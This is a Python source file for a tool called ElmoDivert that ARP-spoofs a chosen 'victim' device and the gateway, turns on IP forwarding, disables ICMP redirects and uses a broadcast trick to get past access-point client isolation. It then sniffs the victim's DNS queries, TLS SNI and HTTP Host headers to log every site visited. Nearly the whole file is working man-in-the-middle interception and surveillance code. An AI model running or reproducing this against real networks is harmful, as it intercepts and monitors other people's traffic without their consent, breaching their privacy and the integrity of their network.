import os
import subprocess
import threading
import time

from scapy.all import ARP, AsyncSniffer, Ether, sendp, srp, IP, DNS, DNSQR, TCP, Raw, get_if_hwaddr

from constants import IS_LINUX, IS_WINDOWS
from tools.utils import _find_cmd, threaded

if IS_WINDOWS:
    from subprocess import CREATE_NO_WINDOW, STARTUPINFO, STARTF_USESHOWWINDOW, SW_HIDE


def _no_window_kwargs():
    if not IS_WINDOWS:
        return {}
    si = STARTUPINFO()
    si.dwFlags |= STARTF_USESHOWWINDOW
    si.wShowWindow = SW_HIDE
    return {'startupinfo': si, 'creationflags': CREATE_NO_WINDOW}


def _write_proc_file(path_str: str, value: str) -> bool:
    try:
        with open(path_str, 'w', encoding='utf-8') as f:
            f.write(f'{value}\n')
        return True
    except PermissionError as e:
        print(f"[IP Forwarding] Permission denied writing {path_str}: {e}")
        return False
    except OSError as e:
        print(f"[IP Forwarding] Failed writing {path_str}: {e}")
        return False


def _read_proc_file(path_str: str) -> str | None:
    try:
        with open(path_str, 'r', encoding='utf-8') as f:
            return f.read().strip()
    except OSError:
        return None


class ElmoDivert:
    def __init__(
        self,
        victim_ip: str,
        gateway_ip: str,
        interface: str = "eth0",
        target_mbits: float = 2.0,
        victim_mac: str = None,
        router_mac: str = None,
        my_mac: str = None,
        callback=None  # Callback(hostname: str | None, protocol: str | None) -> None
    ):
        self.victim_ip = victim_ip
        self.gateway_ip = gateway_ip
        self.interface = interface
        self.target_mbits = target_mbits
        self.victim_mac = victim_mac
        self.router_mac = router_mac
        self.my_mac = my_mac
        self.callback = callback or (lambda h, p: None)
        self.kill_device = False

        # Runtime controls
        self.divert_sleep = 0.0
        self._running = False
        self._spoof_thread = None
        self._capture_thread = None
        self._stop_event = threading.Event()
        self._state_lock = threading.Lock()

        self._to_victim = None
        self._to_victim_broadcast = None
        self._to_router = None
        self._sniffer = None
        self._tls_buffers: dict[tuple, bytearray] = {}
        self._recent_events: dict[tuple, float] = {}

    # ====================== IP FORWARDING ======================

    @staticmethod
    def is_ip_forwarding_enabled(interface: str) -> bool:
        """
        Check if IPv4 forwarding is enabled on the current OS.
        """
        if IS_LINUX:
            global_val = _read_proc_file('/proc/sys/net/ipv4/ip_forward')
            global_enabled = (global_val == '1')

            iface_enabled = True
            if interface and interface != 'NULL':
                iface_path = f'/proc/sys/net/ipv4/conf/{interface}/forwarding'
                if os.path.exists(iface_path):
                    iface_val = _read_proc_file(iface_path)
                    iface_enabled = (iface_val == '1')

            status = global_enabled and iface_enabled
            print(
                f"[IP Forwarding Check] Global: {'Enabled' if global_enabled else 'Disabled'} | "
                f"Interface '{interface}': {'Enabled' if iface_enabled else 'Disabled'}"
            )
            return status

        registry_enabled = False
        interface_enabled = False

        # 1. Check Registry
        try:
            result = subprocess.run(
                ['reg', 'query', 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters',
                 '/v', 'IPEnableRouter'],
                capture_output=True, text=True, check=False, **_no_window_kwargs()
            )
            if result.returncode == 0 and "0x1" in result.stdout:
                registry_enabled = True
        except Exception as e:
            print(f"[Check] Registry query failed: {e}")

        # 2. Check Interface Forwarding via netsh
        try:
            result = subprocess.run(
                ['netsh', 'interface', 'ipv4', 'show', 'interface', f'"{interface}"'],
                capture_output=True, text=True, check=False, **_no_window_kwargs()
            )
            if result.returncode == 0:
                if "Forwarding" in result.stdout and "enabled" in result.stdout.lower():
                    interface_enabled = True
        except Exception as e:
            print(f"[Check] netsh interface check failed: {e}")

        status = registry_enabled and interface_enabled
        print(f"[IP Forwarding Check] Registry: {'Enabled' if registry_enabled else 'Disabled'} | "
              f"Interface '{interface}': {'Enabled' if interface_enabled else 'Disabled'}")

        return status

    @staticmethod
    def enable_ip_forwarding(interface: str):
        """Enable IPv4 forwarding on Linux (/proc + sysctl) or Windows (registry + netsh)."""
        print("Enabling IP forwarding...")

        if IS_LINUX:
            ok = _write_proc_file('/proc/sys/net/ipv4/ip_forward', '1')
            if not ok:
                try:
                    sysctl_cmd = _find_cmd('sysctl')
                    res = subprocess.run(
                        [sysctl_cmd, '-w', 'net.ipv4.ip_forward=1'],
                        check=False, capture_output=True, text=True
                    )
                    if res.returncode != 0:
                        print(f"[IP Forwarding] sysctl fallback failed: {res.stderr.strip()}")
                except Exception as e:
                    print(f"[IP Forwarding] sysctl fallback error: {e}")

            if interface and interface != 'NULL':
                iface_fwd = f'/proc/sys/net/ipv4/conf/{interface}/forwarding'
                if os.path.exists(iface_fwd):
                    _write_proc_file(iface_fwd, '1')
                # Disable ICMP redirects so the Linux kernel does not bypass MITM watching
                iface_redir = f'/proc/sys/net/ipv4/conf/{interface}/send_redirects'
                if os.path.exists(iface_redir):
                    _write_proc_file(iface_redir, '0')
            all_redir = '/proc/sys/net/ipv4/conf/all/send_redirects'
            if os.path.exists(all_redir):
                _write_proc_file(all_redir, '0')

            if ElmoDivert.is_ip_forwarding_enabled(interface):
                print("IP forwarding enabled.")
            else:
                print("Failed to enable IP forwarding. Run as root or with appropriate privileges.")
            return

        # Windows Registry method
        try:
            subprocess.run(
                ['reg', 'add', 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters',
                 '/v', 'IPEnableRouter', '/t', 'REG_DWORD', '/d', '1', '/f'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print("[1] Registry IPEnableRouter enabled")
        except Exception as e:
            print(f"[1] Failed to enable IP forwarding (registry): {e}")

        # netsh interface method
        try:
            subprocess.run(
                ['netsh', 'interface', 'ipv4', 'set', 'interface', f'"{interface}"', 'forwarding=enabled'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print(f"[2] Interface '{interface}' forwarding enabled")
        except Exception as e:
            print(f"[2] Failed to enable interface forwarding: {e}")

        time.sleep(0.5)
        if ElmoDivert.is_ip_forwarding_enabled(interface):
            print("IP forwarding appears to be enabled.")
        else:
            print("IP forwarding may still need a system reboot to take effect.")

    @staticmethod
    def disable_ip_forwarding(interface: str):
        """Disable IPv4 forwarding on Linux (/proc + sysctl) or Windows (registry + netsh)."""
        print("Disabling IP forwarding...")

        if IS_LINUX:
            ok = _write_proc_file('/proc/sys/net/ipv4/ip_forward', '0')
            if not ok:
                try:
                    sysctl_cmd = _find_cmd('sysctl')
                    res = subprocess.run(
                        [sysctl_cmd, '-w', 'net.ipv4.ip_forward=0'],
                        check=False, capture_output=True, text=True
                    )
                    if res.returncode != 0:
                        print(f"[IP Forwarding] sysctl fallback failed: {res.stderr.strip()}")
                except Exception as e:
                    print(f"[IP Forwarding] sysctl fallback error: {e}")

            if interface and interface != 'NULL':
                iface_fwd = f'/proc/sys/net/ipv4/conf/{interface}/forwarding'
                if os.path.exists(iface_fwd):
                    _write_proc_file(iface_fwd, '0')
            return

        # Windows Registry method
        try:
            subprocess.run(
                ['reg', 'add', 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\Tcpip\\Parameters',
                 '/v', 'IPEnableRouter', '/t', 'REG_DWORD', '/d', '0', '/f'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print("[1] Registry IPEnableRouter disabled")
        except Exception as e:
            print(f"[1] Failed to disable IP forwarding (registry): {e}")

        # netsh interface method
        try:
            subprocess.run(
                ['netsh', 'interface', 'ipv4', 'set', 'interface', f'"{interface}"', 'forwarding=disabled'],
                check=True, capture_output=True, **_no_window_kwargs()
            )
            print(f"[2] Interface '{interface}' forwarding disabled")
        except Exception as e:
            print(f"[2] Failed to disable interface forwarding: {e}")

    # ====================== ARP SPOOFING & RESTORE ======================

    def _build_arp_packets(self):
        if not self.my_mac:
            self.my_mac = get_if_hwaddr(self.interface)

        self._to_victim = Ether(dst=self.victim_mac) / ARP(
            op=2, psrc=self.gateway_ip, hwsrc=self.my_mac,
            hwdst=self.victim_mac, pdst=self.victim_ip
        )

        # Broadcast fallback — some APs with client/band isolation only
        # drop direct unicast frames between clients while still flooding
        # broadcast, so this can land where the unicast reply above can't.
        self._to_victim_broadcast = Ether(dst='FF:FF:FF:FF:FF:FF') / ARP(
            op=1, psrc=self.gateway_ip, hwsrc=self.my_mac,
            hwdst='FF:FF:FF:FF:FF:FF', pdst=self.victim_ip
        )

        self._to_router = Ether(dst=self.router_mac) / ARP(
            op=2, psrc=self.victim_ip, hwsrc=self.my_mac,
            hwdst=self.router_mac, pdst=self.gateway_ip
        )

    def _restore_arp(self):
        if not self.interface or self.interface == 'NULL':
            return
        if not (self.victim_mac and self.router_mac and self.victim_ip and self.gateway_ip):
            return

        to_victim = Ether(dst=self.victim_mac) / ARP(
            op=2, psrc=self.gateway_ip, hwsrc=self.router_mac,
            hwdst=self.victim_mac, pdst=self.victim_ip
        )
        to_router = Ether(dst=self.router_mac) / ARP(
            op=2, psrc=self.victim_ip, hwsrc=self.victim_mac,
            hwdst=self.router_mac, pdst=self.gateway_ip
        )
        try:
            for _ in range(3):
                sendp(to_victim, iface=self.interface, verbose=0)
                sendp(to_router, iface=self.interface, verbose=0)
        except Exception as e:
            print(f"[ElmoDivert] ARP restore error: {e}")

    def _arp_spoof_worker(self):
        if not self._to_victim or not self._to_router:
            self._build_arp_packets()

        print("ARP spoofing started...")
        while not self._stop_event.is_set():
            try:
                sendp(self._to_victim, iface=self.interface, verbose=0)
                sendp(self._to_victim_broadcast, iface=self.interface, verbose=0)
                sendp(self._to_router, iface=self.interface, verbose=0)
            except PermissionError as e:
                print(f"[ARP spoof permission error] {e}")
                break
            except Exception as e:
                print(f"[ARP spoof error] {e}")
            self._stop_event.wait(0.75)

    def is_same_segment(self, timeout: float = 1.5) -> bool:
        """
        Pre-flight check: send a direct ARP request for victim_ip and see
        if a reply actually comes back from victim_mac. If the device is
        isolated on another band/SSID/VLAN, no reply will arrive — this
        lets callers fail fast with a clear message instead of silently
        starting a watcher that will never capture anything.
        """
        if not self.my_mac:
            self.my_mac = get_if_hwaddr(self.interface)

        probe = Ether(dst='FF:FF:FF:FF:FF:FF') / ARP(
            op=1, hwsrc=self.my_mac, pdst=self.victim_ip
        )

        try:
            answered, _ = srp(probe, iface=self.interface, timeout=timeout, verbose=0)
        except Exception as e:
            print(f"[is_same_segment] probe failed: {e}")
            return False

        for _, reply in answered:
            replying_mac = reply[ARP].hwsrc.upper()
            if self.victim_mac and replying_mac == self.victim_mac.upper():
                return True
            if not self.victim_mac:
                return True

        return False

    def _extract_sni(self, payload: bytes) -> str | None:
        try:
            if len(payload) < 43 or payload[0] != 0x16:
                return None
            pos = 5
            if payload[pos] != 1:
                return None
            pos += 4
            pos += 2 + 32
            if pos >= len(payload):
                return None
            pos += 1 + payload[pos]
            if pos + 2 > len(payload):
                return None
            pos += 2 + int.from_bytes(payload[pos:pos + 2], 'big')
            if pos >= len(payload):
                return None
            pos += 1 + payload[pos]

            if pos + 2 > len(payload):
                return None
            ext_len = int.from_bytes(payload[pos:pos + 2], 'big')
            pos += 2
            end = min(pos + ext_len, len(payload))

            while pos < end:
                if pos + 4 > end:
                    break
                ext_type = int.from_bytes(payload[pos:pos + 2], 'big')
                ext_size = int.from_bytes(payload[pos + 2:pos + 4], 'big')
                pos += 4

                if ext_type == 0x0000:
                    if pos + 5 > end:
                        return None
                    name_len = int.from_bytes(payload[pos + 3:pos + 5], 'big')
                    if pos + 5 + name_len > end:
                        return None
                    sni = payload[pos + 5:pos + 5 + name_len].decode('utf-8', errors='ignore')
                    return sni or None
                pos += ext_size
        except Exception:
            pass
        return None

    def _process_packet(self, pkt):
        if self._stop_event.is_set():
            return

        hostname = None
        protocol = "UNKNOWN"

        if pkt.haslayer(DNS) and pkt[DNS].qd:
            try:
                qname = pkt[DNSQR].qname.decode('utf-8', errors='ignore').rstrip('.')
                if qname:
                    hostname, protocol = qname, "DNS"
            except Exception:
                pass

        elif pkt.haslayer(TCP) and pkt[TCP].dport == 443:
            try:
                payload = bytes(pkt[Raw].load) if pkt.haslayer(Raw) else bytes(pkt[TCP].payload)
                if payload:
                    sni = self._extract_sni(payload)
                    if not sni and pkt.haslayer(IP):
                        # Reassemble multi-segment TLS ClientHello (e.g. iOS post-quantum ML-KEM > 1500B)
                        flow_key = (pkt[IP].src, pkt[TCP].sport, pkt[IP].dst, pkt[TCP].dport)
                        buf = self._tls_buffers.get(flow_key)
                        if payload[0] == 0x16 and len(payload) >= 6 and payload[5] == 1:
                            buf = bytearray(payload)
                            self._tls_buffers[flow_key] = buf
                        elif buf is not None:
                            buf.extend(payload)
                            sni = self._extract_sni(bytes(buf))
                            if sni or len(buf) > 4096:
                                self._tls_buffers.pop(flow_key, None)
                        if len(self._tls_buffers) > 128:
                            self._tls_buffers.clear()
                    if sni:
                        hostname, protocol = sni, "HTTPS"
            except Exception:
                pass

        elif pkt.haslayer(TCP) and pkt[TCP].dport == 80:
            try:
                payload = bytes(pkt[Raw].load) if pkt.haslayer(Raw) else bytes(pkt[TCP].payload)
                if payload and payload.startswith((b'GET', b'POST', b'HEAD', b'PUT', b'DELETE', b'PATCH')):
                    host_line = next(
                        (l for l in payload.split(b'\r\n') if l.lower().startswith(b'host:')),
                        None
                    )
                    if host_line:
                        hostname = host_line.split(b':', 1)[1].strip().decode(errors='ignore')
                        if hostname:
                            protocol = "HTTP"
            except Exception:
                pass

        if hostname and self.callback:
            # Deduplicate twin frames (incoming from victim + forwarded to router on same iface)
            now = time.monotonic()
            event_key = (protocol, hostname)
            last_seen = self._recent_events.get(event_key, 0.0)
            if now - last_seen < 1.0:
                return
            self._recent_events[event_key] = now
            if len(self._recent_events) > 256:
                self._recent_events.clear()
            print(f"[ElmoDivert] {protocol} → {hostname}")
            self.callback(hostname, protocol)

    def _capture_worker(self):
        filter_str = f"host {self.victim_ip} and (port 53 or port 443 or port 80)"
        print(f"Starting capture on {self.interface}...")

        try:
            self._sniffer = AsyncSniffer(
                filter=filter_str,
                prn=self._process_packet,
                store=0,
                iface=self.interface,
            )
            self._sniffer.start()
            self._stop_event.wait()
        except Exception as e:
            print(f"Capture error: {e}")
        finally:
            if self._sniffer is not None:
                try:
                    self._sniffer.stop()
                except Exception:
                    pass
                self._sniffer = None
            print("Capture stopped.")

    def start(self):
        with self._state_lock:
            if self._running:
                print("Already running.")
                return

            self._stop_event.clear()
            if not ElmoDivert.is_ip_forwarding_enabled(self.interface):
                ElmoDivert.enable_ip_forwarding(self.interface)

            self._spoof_thread = threading.Thread(target=self._arp_spoof_worker, daemon=True)
            self._capture_thread = threading.Thread(target=self._capture_worker, daemon=True)

            self._spoof_thread.start()
            self._capture_thread.start()

            self._running = True
            print("ElmoDivert started.")

    def _stop_impl(self):
        with self._state_lock:
            if not self._running:
                return
            self._stop_event.set()
            capture_t = self._capture_thread
            spoof_t = self._spoof_thread

        print("Stopping ElmoDivert...")
        if capture_t and capture_t.is_alive() and capture_t is not threading.current_thread():
            capture_t.join(timeout=3)
        if spoof_t and spoof_t.is_alive() and spoof_t is not threading.current_thread():
            spoof_t.join(timeout=3)

        self._restore_arp()

        with self._state_lock:
            self._running = False

        print("ElmoDivert stopped.")
        if self.callback:
            try:
                self.callback(None, None)
            except Exception:
                pass

    @threaded
    def stop(self):
        self._stop_impl()

    def is_running(self) -> bool:
        with self._state_lock:
            return self._running
